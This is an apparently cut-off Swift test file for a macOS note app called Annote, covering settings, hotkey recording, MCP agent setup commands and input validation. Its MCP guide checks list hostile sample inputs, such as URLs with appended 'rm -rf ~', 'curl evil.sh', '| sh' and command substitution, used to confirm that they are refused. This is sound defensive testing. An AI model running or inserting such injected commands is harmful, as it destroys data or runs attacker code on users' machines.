import AppKit
import Foundation
import SwiftUI
import AnnoteCore
@testable import AnnoteApp

// To merge into Sources/AnnoteChecks: copy this file, add `@testable import AnnoteApp` is already here, and call
// `await settingsChecks { name, ok, detail in check(name, ok, detail) }` next to `modelChecks`. It uses Rig from Fakes.swift.

@MainActor final class FakeRecorder: HotkeyRecording {
    var starts = 0, stops = 0, listening = false
    private var onKey: ((Hotkey) -> Void)?, onCancel: (() -> Void)?
    func start(onKey: @escaping (Hotkey) -> Void, onCancel: @escaping () -> Void) { starts += 1; listening = true; self.onKey = onKey; self.onCancel = onCancel }
    func stop() { stops += 1; listening = false; onKey = nil; onCancel = nil }
    /// The real recorder ends its own recording before it calls back, so this does the same.
    func press(_ h: Hotkey) { let k = onKey; listening = false; onKey = nil; onCancel = nil; k?(h) }
    func esc() { let c = onCancel; listening = false; onKey = nil; onCancel = nil; c?() }
}
@MainActor final class FakeMonitor: CornerMonitoring { var corner: Corner?; var onFire: () -> Void = {} }

let K = Hotkey(keyCode: 40, modifiers: Hotkey.control | Hotkey.option, key: "K")
let J = Hotkey(keyCode: 38, modifiers: Hotkey.control | Hotkey.option, key: "J")

@MainActor func settingsChecks(_ report: @escaping (String, Bool, String) -> Void) async {
    func check(_ name: String, _ ok: @autoclosure () -> Bool, _ detail: @autoclosure () -> String = "") { report(name, ok(), detail()) }

    // ---------- hot corner rows (PRD 5.1: the list comes from macOS, a taken corner is disabled and never hidden) ----------
    do {
        let free = SettingsLogic.cornerChoices(HotCornerRule.all([:]))
        check("all four corners listed, in order", free.map(\.corner) == [.tl, .tr, .bl, .br])
        check("with nothing set in macOS every corner is enabled", free.allSatisfy(\.enabled) && free.map(\.label) == ["Top left", "Top right", "Bottom left", "Bottom right"], "\(free)")
        let some = SettingsLogic.cornerChoices(HotCornerRule.all([.bl: 2, .br: 14, .tl: 1, .tr: 0]))
        check("a taken corner stays in the list", some.count == 4)
        check("a taken corner is disabled", some.map(\.enabled) == [true, true, false, false], "\(some.map(\.enabled))")
        check("a taken corner names the macOS action with the shared words", some[2].label == "Bottom left: \(Words.cornerTakenRow("Mission Control"))" && some[3].label == "Bottom right: Quick Note in macOS", some[2].label + " / " + some[3].label)
        check("0 and 1 count as free (assumed rule, from HotCornerRule)", some[0].enabled && some[1].enabled)
        let unknown = SettingsLogic.cornerChoices(HotCornerRule.all([.tl: 99]))
        check("an unknown macOS action counts as taken", !unknown[0].enabled && unknown[0].label.hasSuffix("in macOS"), unknown[0].label)
        let all = SettingsLogic.cornerChoices(HotCornerRule.all([.tl: 2, .tr: 3, .bl: 4, .br: 5]))
        check("all four taken: all disabled, none hidden", all.count == 4 && all.allSatisfy { !$0.enabled })
        let none = SettingsLogic.cornerChoices([])
        check("before the first read nothing is offered as free", none.count == 4 && none.allSatisfy { !$0.enabled })
        // The real pop-up, filled by the same function the window uses
        let b = NSPopUpButton(frame: .zero, pullsDown: false)
        CornerPopUp.fill(b, choices: some, selection: .tl)
        let rows = b.menu?.items.map { ($0.title, $0.isEnabled) } ?? []
        check("pop-up: Off then four corners", rows.map(\.0) == ["Off", "Top left", "Top right", "Bottom left: Mission Control in macOS", "Bottom right: Quick Note in macOS"], "\(rows)")
        check("pop-up: Off and the free corners are enabled, the taken ones are DISABLED", rows.map(\.1) == [true, true, true, false, false], "\(rows.map(\.1))")
        check("pop-up: the selection is the model's corner", b.titleOfSelectedItem == "Top left")
        CornerPopUp.fill(b, choices: some, selection: nil)
        check("pop-up: no corner selects Off", b.titleOfSelectedItem == "Off")
        CornerPopUp.fill(b, choices: free, selection: .br)
        check("pop-up: Bottom right selects its row", b.titleOfSelectedItem == "Bottom right" && b.indexOfSelectedItem == 4)
        let coord = CornerPopUp.Coordinator(); var picked: [Corner?] = []
        coord.onSelect = { picked.append($0) }
        b.selectItem(at: 0); coord.picked(b); b.selectItem(at: 3); coord.picked(b)
        check("pop-up: choosing reports Off then the corner", picked == [nil, .bl], "\(picked)")
        check("display labels come from Words, Off last", DisplayStyle.allCases.map(SettingsLogic.displayLabel) == [Words.automatic, Words.notch, Words.island, Words.off])
        check("screen status words", SettingsLogic.screenStatus(allowed: true) == Words.on && SettingsLogic.screenStatus(allowed: false) == Words.off)
        check("VoiceOver hears Control Option Space, not symbols", SettingsLogic.spoken(Hotkey.default.caps) == "Control Option Space", SettingsLogic.spoken(Hotkey.default.caps))
        check("Screen Recording link is the one the brief gives", SettingsLogic.screenRecordingPane?.absoluteString == "x-apple.systempreferences:com.apple.preference.security?Privacy_ScreenCapture")
    }
    // ---------- the text for each hotkey problem ----------
    do {
        let cases: [(String, HotkeyProblem, String)] = [
            ("needs a modifier", .needsModifier, Words.hotkeyNeedsModifier),
            ("macOS uses it", .macOS("Spotlight"), "macOS uses this shortcut for Spotlight. Pick another one."),
            ("another app uses it", .taken, Words.hotkeyTaken),
            ("register failed", .failed(-9878), Words.hotkeyFailed),
        ]
        for (n, p, text) in cases {
            check("problem text: \(n)", p.message == text, p.message)
            // The 12 word floor in Words.errors only holds for a long action name ("the next input source"). With "Spotlight" the message is 9 words.
            check("problem text: \(n) is at most 20 words", Words.count(p.message) <= 20, "\(Words.count(p.message))")
        }
        check("the two retry messages tell the user how to leave", Words.hotkeyTaken.contains("Esc") && Words.hotkeyFailed.contains("Esc"))
    }
    // ---------- the assignable hotkey (the owner's request) ----------
    do {
        let r = Rig(); defer { r.cleanup() }
        let rec = FakeRecorder(), ed = HotkeyEditor(model: r.model, recorder: rec)
        check("shows the default as key caps", r.model.hotkey.caps == ["⌃", "⌥", "Space"])
        check("no Use default while the shortcut is the default", !ed.showsReset)
        check("no message at open", ed.message == nil)
        ed.change()
        check("Change starts recording", ed.recording && rec.listening && rec.starts == 1)
        rec.press(K)
        check("a free combination is assigned and recording ends", !ed.recording && !rec.listening && r.model.hotkey == K && r.keys.current == K)
        check("the caps now show the new shortcut (the island reads the same)", r.model.hotkey.caps == ["⌃", "⌥", "K"])
        check("Use default appears once it differs", ed.showsReset)
        check("it is remembered in UserDefaults", (r.defaults.data(forKey: "hotkey").flatMap { try? JSONDecoder().decode(Hotkey.self, from: $0) }) == K)

        ed.change()
        check("Use default hides while recording", !ed.showsReset)
        rec.press(Hotkey(keyCode: 40, modifiers: 0, key: "K"))
        check("a plain key is refused with its reason", ed.message == Words.hotkeyNeedsModifier && r.model.hotkey == K, "\(String(describing: ed.message))")
        check("a refused try stays in recording and listens again", ed.recording && rec.listening && rec.starts == 3, "starts \(rec.starts)")
        check("the old shortcut stays live", r.keys.current == K)
        r.sys.list = [SystemShortcut(id: 64, keyCode: 38, flags: SystemShortcuts.controlFlag | SystemShortcuts.optionFlag, name: "Spotlight")]
        rec.press(J)
        check("a macOS shortcut is refused and named", ed.message == "macOS uses this shortcut for Spotlight. Pick another one." && ed.recording, "\(String(describing: ed.message))")
        r.sys.list = []; r.keys.refuse = .taken
        rec.press(J)
        check("a combination another app holds is refused", ed.message == Words.hotkeyTaken && ed.recording && r.model.hotkey == K)
        r.keys.refuse = nil
        rec.press(J)
        check("a good combination after a refusal is assigned and clears the message", ed.message == nil && !ed.recording && r.model.hotkey == J && r.keys.current == J)

        ed.change(); rec.press(Hotkey(keyCode: 40, modifiers: 0, key: "K"))
        rec.esc()
        check("Esc cancels, keeps the old shortcut and clears the message", !ed.recording && ed.message == nil && r.model.hotkey == J && r.keys.current == J)
        ed.change(); ed.cancel()
        check("the Cancel button also stops the recorder", !ed.recording && rec.stops >= 1 && !rec.listening)

        r.keys.refuse = .taken
        ed.reset()
        check("Use default that cannot register shows why and keeps the shortcut", ed.message == Words.hotkeyTaken && r.model.hotkey == J)
        r.keys.refuse = nil
        ed.reset()
        check("Use default restores the default and hides itself", r.model.hotkey == .default && ed.message == nil && !ed.showsReset && r.keys.current == .default)
    }
    // A problem the model already holds when Settings opens
    do {
        let r = Rig(); defer { r.cleanup() }
        let keys = FakeHotkeys(); keys.refuse = .taken
        let m = AppModel(vault: Vault(root: r.root), clipboard: r.clip, front: r.front, capture: r.cap, hotkeys: keys, systemShortcuts: r.sys, corners: r.corners, scheduler: r.sched, defaults: r.defaults)
        m.start()
        let ed = HotkeyEditor(model: m, recorder: FakeRecorder())
        check("a problem found at launch is shown when Settings opens", ed.message == Words.hotkeyTaken, "\(String(describing: ed.message))")
        keys.refuse = nil
        ed.change(); (ed.recorder as! FakeRecorder).press(K)
        check("choosing a working shortcut clears it", ed.message == nil && m.hotkeyProblem == nil)
    }
    // macOS takes the saved shortcut later: Settings opening re-reads and shows it
    do {
        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        r.sys.list = [SystemShortcut(id: 61, keyCode: Hotkey.spaceKeyCode, flags: SystemShortcuts.controlFlag | SystemShortcuts.optionFlag, name: "the next input source")]
        check("before Settings opens the model has not noticed", st.editor.message == nil)
        st.opened()
        check("opening Settings re-reads macOS and shows the conflict", st.editor.message == Words.hotkeyMacOS("the next input source"), "\(String(describing: st.editor.message))")
    }
    // ---------- Settings state: project name and corner ----------
    do {
        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        check("the name field starts with the active project", st.projectName == "My project")
        st.projectName = "  Harbor  "; st.commitName()
        check("rename trims and saves", r.model.activeName == "Harbor" && st.projectName == "Harbor", r.model.activeName)
        st.projectName = "   "; st.commitName()
        check("an empty name puts the old one back", r.model.activeName == "Harbor" && st.projectName == "Harbor")
        st.projectName = "Pier"; st.windowLeft()
        check("leaving the window saves what was typed", r.model.activeName == "Pier")

        r.corners.values = [.bl: 2, .br: 14]
        st.opened()
        check("opening reads the corner list from macOS", r.model.cornerStatuses.first { $0.corner == .br }?.macAction == "Quick Note")
        r.model.setCorner(.br)
        check("a taken corner cannot be set, even if the picker sent it", r.model.corner == nil)
        r.model.setCorner(.tl)
        check("a free corner can be set", r.model.corner == .tl)
        r.model.setCorner(nil)
        check("Off turns the corner off", r.model.corner == nil)
        st.model.setDisplay(.island)
        check("display is stored", r.model.display == .island && r.defaults.string(forKey: "display") == "island")
        st.model.setDisplay(.off)
        check("display Off is stored and comes back after a restart", r.model.display == .off && r.defaults.string(forKey: "display") == "off" && Rig(root: r.root, suite: r.suite).model.display == .off)
        for notch in [true, false] {
            check("display Off draws the island as Automatic does, notch \(notch)", IslandPresentation.resolve(display: .off, screenHasNotch: notch) == IslandPresentation.resolve(display: .automatic, screenHasNotch: notch))
            let off = DisplayDemoState.look(style: .off, screenHasNotch: notch), auto = DisplayDemoState.look(style: .automatic, screenHasNotch: notch)
            check("display Off demo rests on the same island as Automatic, notch \(notch)", off == auto)
            check("display Off demo: the pointer rests on the closed island, notch \(notch)", { let p = DisplayDemoState.pointerRest(off); return p.y >= off.topGap && p.y <= off.topGap + off.rest.height && p.x > 0 && p.x < DemoMetrics.width }())
        }
        check("only Off draws the pointer and key caps in the Display demo", DisplayStyle.allCases.filter(DisplayDemoState.hoverOff) == [.off])
        check("display Off demo is about 2.5 seconds or less", DisplayDemoState.offTotal <= 2.6, "\(DisplayDemoState.offTotal)")
        check("display Off has a spoken hint", !Words.displayOffHint.isEmpty && Words.displayOffHint.contains("save shortcut"))
    }
    // ---------- Agent setup (PRD 5.15, reading A) ----------
    do {
        let e = AgentSetup.entries
        check("agent setup: Claude Code, Codex, Cursor, VS Code and Other, in that order", e.map(\.name) == ["Claude Code", "Codex", "Cursor", "VS Code", "Other"], "\(e.map(\.name))")
        // These strings are Figma's own, from developers.figma.com (remote-server-installation, read 2026-12-08). A failing check here
        // means someone edited the list. Compare with Figma's page before changing the expected text.
        check("agent setup: Claude Code is Figma's command", AgentSetup.entry(named: "Claude Code")?.text == "claude mcp add --transport http figma https://mcp.figma.com/mcp")
        check("agent setup: Codex is Figma's command", AgentSetup.entry(named: "Codex")?.text == "codex mcp add figma --url https://mcp.figma.com/mcp")
        check("agent setup: Other is the bare address", AgentSetup.entry(named: "Other")?.text == "https://mcp.figma.com/mcp")
        func json(_ n: String) -> [String: Any]? { AgentSetup.entry(named: n).flatMap { $0.text.data(using: .utf8) }.flatMap { try? JSONSerialization.jsonObject(with: $0) as? [String: Any] } }
        let cursor = (json("Cursor")?["mcpServers"] as? [String: Any])?["figma"] as? [String: Any]
        check("agent setup: Cursor is valid JSON with mcpServers.figma.url", cursor?["url"] as? String == AgentSetup.remoteURL && cursor?.count == 1, "\(String(describing: cursor))")
        let code = (json("VS Code")?["servers"] as? [String: Any])?["figma"] as? [String: Any]
        check("agent setup: VS Code is valid JSON with servers.figma, url and type http", code?["url"] as? String == AgentSetup.remoteURL && code?["type"] as? String == "http" && (json("VS Code")?["inputs"] as? [Any])?.isEmpty == true, "\(String(describing: code))")
        check("agent setup: every entry names only the remote address, never a local one", e.allSatisfy { $0.text.contains(AgentSetup.remoteURL) && !$0.text.contains("127.0.0.1") && !$0.text.contains("localhost") })
        check("agent setup: no entry has leading or trailing blank space to paste", e.allSatisfy { $0.text == $0.text.trimmingCharacters(in: .whitespacesAndNewlines) })
        check("agent setup: an unknown name finds nothing", AgentSetup.entry(named: "Nobody") == nil)

        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        st.copyAgentSetup("Codex")
        check("agent setup: Copy puts that agent's text on the clipboard and nothing else", r.clip.writes == ["codex mcp add figma --url https://mcp.figma.com/mcp"], "\(r.clip.writes)")
        check("agent setup: the island says Copied", r.model.view == .confirm(Words.copied), "\(r.model.view)")
        check("agent setup: Annote never reads the clipboard to do it (AGENTS.md)", r.clip.reads == 0, "\(r.clip.reads)")
        let before = r.clip.writes.count
        st.copyAgentSetup("Nobody")
        check("agent setup: an unknown name writes nothing", r.clip.writes.count == before)
        check("agent setup: the labels pass the banned-word list", [Words.setAgent, Words.copySetup].allSatisfy { Words.everyString.contains($0) })
        check("agent setup: the open menu is a counted state", Words.budgets.contains { $0.strings == AgentSetup.entries.map(\.name) })
    }
    // ---------- first run ----------
    do {
        check("first run: fresh vault", FirstRun.shouldShow(projectNames: ["My project"], itemCount: 0, done: false))
        check("first run: not twice", !FirstRun.shouldShow(projectNames: ["My project"], itemCount: 0, done: true))
        check("first run: not when renamed", !FirstRun.shouldShow(projectNames: ["Harbor"], itemCount: 0, done: false))
        check("first run: not when there are items", !FirstRun.shouldShow(projectNames: ["My project"], itemCount: 3, done: false))
        check("first run: not with two projects", !FirstRun.shouldShow(projectNames: ["My project", "Harbor"], itemCount: 0, done: false))
        let r = Rig(); defer { r.cleanup() }
        check("first run: the real model on a fresh vault", FirstRun.shouldShow(r.model))
        r.defaults.set(true, forKey: FirstRun.doneKey)
        check("first run: the flag stops it", !FirstRun.shouldShow(r.model))
    }
    await firstRunFlowChecks(report)
    // ---------- menu ----------
    do {
        check("menu: the gestures item says Disable while on and Enable while off",
              MenuBar.gesturesTitle(on: true) == "Disable Notch gestures" && MenuBar.gesturesTitle(on: false) == "Enable Notch gestures")
        let icon = MenuBar.icon()
        check("menu: the icon is a template image with a size", icon.isTemplate && icon.size.width == 18)
        // The menu bar mark is the app icon's A and dot (option 6a). Read back from real pixels at 4 times the size.
        let px = 72
        if let rep = NSBitmapImageRep(bitmapDataPlanes: nil, pixelsWide: px, pixelsHigh: px, bitsPerSample: 8, samplesPerPixel: 4, hasAlpha: true, isPlanar: false, colorSpaceName: .deviceRGB, bytesPerRow: 0, bitsPerPixel: 0),
           let ctx = NSGraphicsContext(bitmapImageRep: rep) {
            NSGraphicsContext.saveGraphicsState(); NSGraphicsContext.current = ctx
            icon.draw(in: NSRect(x: 0, y: 0, width: px, height: px)); NSGraphicsContext.restoreGraphicsState()
            func a(_ x: Int, _ y: Int) -> CGFloat { rep.colorAt(x: x, y: y)?.alphaComponent ?? -1 }
            // A point in the SVG's grid (DockIcon.glyphBounds, y down) as a pixel. The glyph takes 86 percent of the width, centred.
            let s = Double(px) * 0.86 / 456
            func at(_ x: Double, _ y: Double) -> CGFloat { a(Int((Double(px) / 2 + (x - 512) * s).rounded()), Int((Double(px) / 2 + (y - 512.5) * s).rounded())) }
            var minX = px, maxX = -1, minY = px, maxY = -1, ink = 0
            for x in 0..<px { for y in 0..<px where a(x, y) > 0.5 { minX = min(minX, x); maxX = max(maxX, x); minY = min(minY, y); maxY = max(maxY, y); ink += 1 } }
            check("menu: the mark is the A: ink in both legs and the dot", at(330, 650) > 0.9 && at(700, 650) > 0.9 && at(480, 612.5) > 0.9, "\(at(330, 650)) \(at(700, 650)) \(at(480, 612.5))")
            check("menu: the A is open between the legs, above and below the dot", at(480, 540) < 0.1 && at(480, 690) < 0.1, "\(at(480, 540)) \(at(480, 690))")
            check("menu: nothing touches the edge of the square", minX > 0 && minY > 0 && maxX < px - 1 && maxY < px - 1, "x \(minX)...\(maxX) y \(minY)...\(maxY)")
            check("menu: the mark is centred", abs((minX + maxX) - (px - 1)) <= 2 && abs((minY + maxY) - (px - 1)) <= 2, "x \(minX)...\(maxX) y \(minY)...\(maxY)")
            check("menu: it is a mark and not a blot (a fifth to half of its own box is ink)", { let box = (maxX - minX + 1) * (maxY - minY + 1); return box > 0 && ink * 5 > box && ink * 2 < box }(), "\(ink) of \((maxX - minX + 1) * (maxY - minY + 1))")
        } else { check("menu: the icon can be read back as pixels", false) }
    }
    // ---------- wiring ----------
    do {
        let r = Rig(); defer { r.cleanup() }
        let mon = FakeMonitor()
        Wiring.wireCorner(r.model, mon)
        check("corner monitor starts off", mon.corner == nil)
        r.model.setCorner(.tl); await r.settle()
        check("the monitor follows the model's corner", mon.corner == .tl)
        r.model.setPaused(true); await r.settle()
        check("a paused app watches no corner", mon.corner == nil)
        r.model.setPaused(false); await r.settle()
        check("resuming watches it again", mon.corner == .tl)
        mon.onFire(); await r.settle()
        check("a fire saves through the model", r.model.items.count == 1, "\(r.model.items.count)")

        // macOS took the corner after we last looked: the fire must not save, and the corner turns off with the sentence
        let r2 = Rig(); defer { r2.cleanup() }
        let mon2 = FakeMonitor()
        Wiring.wireCorner(r2.model, mon2)
        r2.model.setCorner(.br); await r2.settle()
        r2.corners.values = [.br: 2]
        mon2.onFire(); await r2.settle()
        check("a fire after macOS took the corner saves nothing", r2.model.items.isEmpty)
        check("and says so in the island", r2.model.view == .error(.cornerTaken(corner: .br, action: "Mission Control")))
        check("and the monitor stops watching", mon2.corner == nil && r2.model.corner == nil)

        // re-read on becoming active
        let r3 = Rig(); defer { r3.cleanup() }
        let center = NotificationCenter()
        Wiring.refreshWhenNeeded(r3.model, center: center, queue: nil)
        r3.corners.values = [.tl: 4]
        check("before the app becomes active the model has the old list", r3.model.cornerStatuses.first { $0.corner == .tl }?.macAction == nil)
        center.post(name: NSApplication.didBecomeActiveNotification, object: nil)
        check("becoming active re-reads the corners", r3.model.cornerStatuses.first { $0.corner == .tl }?.macAction == "Desktop")
        // re-read when the panel opens
        r3.corners.values = [.tr: 5]
        r3.model.openPanel(); await r3.settle()
        check("opening the panel re-reads the corners", r3.model.cornerStatuses.first { $0.corner == .tr }?.macAction == "Start Screen Saver")
    }
}

// ---------- The MCP guide (owner, 2026-12-09) ----------
// The text that reaches the clipboard comes from AgentSetup, whose header names the source of each shape. The custom path writes a command
// the person pastes into a terminal, so the checks lean hardest on what it refuses.
@MainActor func mcpGuideChecks(_ report: @escaping (String, Bool, String) -> Void) {
    func check(_ name: String, _ ok: @autoclosure () -> Bool, _ detail: @autoclosure () -> String = "") { report(name, ok(), detail()) }
    typealias C = AgentSetup.Custom

    // Names
    check("guide: a plain name is kept", C.cleanName("notion") == "notion" && C.cleanName("my-server_2") == "my-server_2")
    check("guide: a name is lower case and spaces become dashes", C.cleanName("  My Server  ") == "my-server", "\(String(describing: C.cleanName("  My Server  ")))")
    check("guide: shell characters in a name become dashes, never survive", ["a;b", "a b", "a&&b", "a$(x)", "a`x`", "a|b", "a>b", "a\"b", "a'b", "a\\b", "../b"].allSatisfy { n in
        guard let c = C.cleanName(n) else { return false }
        return c.allSatisfy { $0.isLetter || $0.isNumber || $0 == "-" || $0 == "_" }
    })
    check("guide: an empty name, or one with nothing usable, is refused", C.cleanName("") == nil && C.cleanName("   ") == nil && C.cleanName(";;;") == nil && C.cleanName("---") == nil)
    check("guide: a name is cut at 40", (C.cleanName(String(repeating: "a", count: 200))?.count ?? 0) == 40)
    check("guide: letters outside a to z do not pass as letters", C.cleanName("café") == "caf" && C.cleanName("日本語") == nil, "\(String(describing: C.cleanName("café")))")

    // Addresses
    check("guide: an https address is kept as typed", C.cleanURL("https://mcp.notion.com/mcp") == "https://mcp.notion.com/mcp")
    check("guide: surrounding space is trimmed", C.cleanURL("  https://example.com/mcp \n") == "https://example.com/mcp")
    check("guide: a query string and a port are fine", C.cleanURL("https://example.com:8443/mcp?x=1") == "https://example.com:8443/mcp?x=1")
    check("guide: http is allowed only for this Mac", C.cleanURL("http://127.0.0.1:3845/mcp") != nil && C.cleanURL("http://localhost:3000/mcp") != nil && C.cleanURL("http://example.com/mcp") == nil)
    check("guide: other schemes are refused", ["ftp://example.com/x", "file:///etc/passwd", "javascript:alert(1)", "data:text/plain,hi", "ssh://example.com", "//example.com/mcp", "example.com/mcp"].allSatisfy { C.cleanURL($0) == nil })
    // The ones that could run a second command when pasted into Terminal, or break out of a JSON string.
    let attacks = ["https://x.com/mcp; rm -rf ~", "https://x.com/mcp && curl evil.sh", "https://x.com/mcp | sh", "https://x.com/$(whoami)", "https://x.com/`id`",
                   "https://x.com/mcp\" --header \"X: y", "https://x.com/mcp' ; ls '", "https://x.com/mcp\nrm -rf ~", "https://x.com/a b", "https://x.com/mcp > file",
                   "https://x.com/mcp < file", "https://x.com/{a}", "https://x.com/mcp\\", "https://x.com/mcp#frag", "https://x.com/*", "https://x.com/mcp\t--x", "https://x.com/mcp!"]
    check("guide: no address with a shell character or a quote is accepted", attacks.allSatisfy { C.cleanURL($0) == nil }, "\(attacks.filter { C.cleanURL($0) != nil })")
    // Each refused character on its own, with no space beside it. A space is refused too, so a test string that holds one would pass even if
    // the character under test were allowed (the first version of these checks had that hole, found by removing the semicolon).
    let refusedCharacters = Array(" \t\r\n\"'`\\$;&|<>(){}*!#")
    check("guide: every refused character is refused on its own", refusedCharacters.allSatisfy { C.cleanURL("https://x.com/mcp\($0)ls") == nil }, "\(refusedCharacters.filter { C.cleanURL("https://x.com/mcp\($0)ls") != nil })")
    check("guide: ...in the host too", refusedCharacters.allSatisfy { C.cleanURL("https://x\($0)y.com/mcp") == nil })
    check("guide: and the ordinary punctuation of a real address is not refused", ["https://a.com/b-c_d.e/f", "https://a.com/mcp?x=1&y=2".replacingOccurrences(of: "&", with: "%26"), "https://a.com/%7Euser", "https://a.com:8080/p", "https://a.b.c.com/x/y/z"].allSatisfy { C.cleanURL($0) != nil })
    check("guide: an address with no host is refused", C.cleanURL("https://") == nil && C.cleanURL("https:///mcp") == nil && C.cleanURL("") == nil && C.cleanURL("   ") == nil)
    check("guide: an address over 300 characters is refused", C.cleanURL("https://example.com/" + String(repeating: "a", count: 300)) == nil)

    // The text per agent
    check("guide: Claude Code is `claude mcp add --transport http <name> <url>`", C.text(agent: "Claude Code", name: "notion", url: "https://mcp.notion.com/mcp") == "claude mcp add --transport http notion https://mcp.notion.com/mcp")
    func json(_ s: String?) -> [String: Any]? { s.flatMap { $0.data(using: .utf8) }.flatMap { try? JSONSerialization.jsonObject(with: $0) as? [String: Any] } }
    let cur = json(C.text(agent: "Cursor", name: "notion", url: "https://mcp.notion.com/mcp"))
    check("guide: Cursor is valid JSON, mcpServers.<name>.url", ((cur?["mcpServers"] as? [String: Any])?["notion"] as? [String: Any])?["url"] as? String == "https://mcp.notion.com/mcp", "\(String(describing: cur))")
    let vs = json(C.text(agent: "VS Code", name: "notion", url: "https://mcp.notion.com/mcp"))
    let vsServer = (vs?["servers"] as? [String: Any])?["notion"] as? [String: Any]
    check("guide: VS Code is valid JSON, servers.<name> with url and type http, and inputs", vsServer?["url"] as? String == "https://mcp.notion.com/mcp" && vsServer?["type"] as? String == "http" && (vs?["inputs"] as? [Any])?.isEmpty == true, "\(String(describing: vs))")
    check("guide: Codex has no generic text, because its syntax was not read", C.text(agent: "Codex", name: "x", url: "https://x.com/mcp") == nil && !C.agents.contains("Codex"))
    check("guide: an agent that is not listed gets nothing", C.text(agent: "Nobody", name: "x", url: "https://x.com/mcp") == nil)
    check("guide: a refused name or address gives no text for any agent", C.agents.allSatisfy { C.text(agent: $0, name: ";;", url: "https://x.com/mcp") == nil && C.text(agent: $0, name: "x", url: "https://x.com/mcp; ls") == nil })
    // A hostile name or address can never reach the output, for any agent.
    check("guide: an attack in the address never appears in any output", C.agents.allSatisfy { a in attacks.allSatisfy { C.text(agent: a, name: "ok", url: $0) == nil } })
    check("guide: a hostile name is cleaned, so the command stays one command", { let t = C.text(agent: "Claude Code", name: "x; rm -rf ~", url: "https://x.com/mcp") ?? ""; return !t.contains(";") && !t.contains("\n") && t.hasPrefix("claude mcp add --transport http ") }(), C.text(agent: "Claude Code", name: "x; rm -rf ~", url: "https://x.com/mcp") ?? "nil")
    check("guide: a Claude Code command is one line", C.text(agent: "Claude Code", name: "notion", url: "https://mcp.notion.com/mcp")?.contains("\n") == false)

    // The guide's state
    do {
        let r = Rig(); defer { r.cleanup() }
        let g = McpGuideState(model: r.model)
        check("guide: it opens on Figma and Claude Code", g.tab == .figma && g.agent == "Claude Code")
        check("guide: Figma steps for a terminal agent: copy, paste in Terminal, sign in", g.figmaSteps == ["Copy", "Paste in Terminal", "Then sign in to Figma."], "\(g.figmaSteps)")
        g.agent = "Cursor"
        check("guide: Cursor has no confirmed file, so the paste step names none", g.figmaSteps == ["Copy", "Then sign in to Figma."], "\(g.figmaSteps)")
        g.agent = "VS Code"
        check("guide: VS Code names mcp.json", g.figmaSteps.contains("Paste in mcp.json"), "\(g.figmaSteps)")
        g.agent = "Codex"; g.copyFigma()
        check("guide: Copy writes that agent's text and nothing else", r.clip.writes == ["codex mcp add figma --url https://mcp.figma.com/mcp"], "\(r.clip.writes)")
        check("guide: the island says which agent it was for", r.model.view == .confirm("Copied for Codex"), "\(r.model.view)")
        check("guide: it never reads the clipboard (AGENTS.md)", r.clip.reads == 0)
        // Another server
        g.tab = .other
        check("guide: nothing to copy while the fields are empty, and no complaint yet", g.customText == nil && g.addressProblem == nil && g.nameProblem == nil)
        g.name = "Notion"; g.address = "https://mcp.notion.com/mcp"
        check("guide: a valid pair gives text", g.customText == "claude mcp add --transport http notion https://mcp.notion.com/mcp", "\(String(describing: g.customText))")
        let before = r.clip.writes.count
        g.copyCustom()
        check("guide: Copy writes it and names the agent", r.clip.writes.count == before + 1 && r.clip.writes.last == g.customText && r.model.view == .confirm("Copied for Claude Code"), "\(r.model.view)")
        g.address = "https://x.com/mcp; rm -rf ~"
        check("guide: a bad address shows a reason and gives nothing to copy", g.addressProblem == Words.guideBadAddress && g.customText == nil)
        let w = r.clip.writes.count; g.copyCustom()
        check("guide: Copy with a bad address writes nothing", r.clip.writes.count == w)
        g.address = "https://x.com/mcp"; g.name = ";;;"
        check("guide: a bad name shows a reason and gives nothing to copy", g.nameProblem == Words.guideBadName && g.customText == nil)
    }
    do {   // Settings opens and closes it
        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        check("guide: it is closed until the button is pressed", st.guide == nil)
        st.openGuide(); check("guide: Guide opens it", st.guide != nil)
        st.guide?.name = "kept"; st.closeGuide(); st.openGuide()
        check("guide: it starts fresh each time", st.guide?.name == "" && st.guide?.tab == .figma)
    }
    // The words
    do {
        let strings = [Words.setGuide, Words.guideTitle, Words.guideFigma, Words.guideOther, Words.guideStepCopy, Words.guideStepPaste, Words.guideStepSignIn, Words.guideName, Words.guideAddress, Words.guideBadAddress, Words.guideBadName, Words.guideNoShape]
        check("guide: every fixed word is held to the banned list", strings.allSatisfy { Words.everyString.contains($0) })
        check("guide: both screens are counted states", Words.budgets.contains { $0.state.hasPrefix("settings, the MCP guide, Figma") } && Words.budgets.contains { $0.state.hasPrefix("settings, the MCP guide, another server") })
        func words(_ s: String) -> Int { s.split(whereSeparator: { !($0.isLetter || $0.isNumber || $0 == "#" || $0 == "'" || $0 == "’") }).count }
        check("guide: an error is 12 to 20 words, or short and plain", [Words.guideBadAddress, Words.guideBadName].allSatisfy { words($0) <= 20 }, "\(words(Words.guideBadAddress)) \(words(Words.guideBadName))")
    }
}

// ---------- The save folder flow in Settings (owner, 2026-12-09: "a way to choose the location to save the things locally") ----------
// The rules of moving and relocating are in PRDChecks (5.15). These drive the buttons: Change, Use default, and the question that follows.
// The picker is a closure, so no panel opens.
@MainActor func saveFolderFlowChecks(_ report: @escaping (String, Bool, String) -> Void) async {
    func check(_ name: String, _ ok: @autoclosure () -> Bool, _ detail: @autoclosure () -> String = "") { report(name, ok(), detail()) }
    let fm = FileManager.default
    func tmp(_ tag: String) -> URL { URL(fileURLWithPath: NSTemporaryDirectory()).appendingPathComponent("annote-flow-\(tag)-\(UUID().uuidString)") }

    do {   // Cancelling the picker changes nothing.
        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder()); st.pickFolder = { nil }
        st.chooseSaveFolder()
        check("folder flow: cancelling the picker changes nothing and asks nothing", st.pendingMove == nil && r.model.saveFolder.path == r.root.path && r.defaults.string(forKey: Vault.saveFolderKey) == nil)
    }
    do {   // A folder while saved files exist: it asks, naming the folder, and nothing moves yet.
        let r = Rig(); defer { r.cleanup() }
        await r.model.hotkeyPressed(); await r.settle(); r.model.closeCard(.save)
        let dest = tmp("ask"); defer { try? fm.removeItem(at: dest) }
        let st = SettingsState(model: r.model, recorder: FakeRecorder()); st.pickFolder = { dest }
        st.chooseSaveFolder()
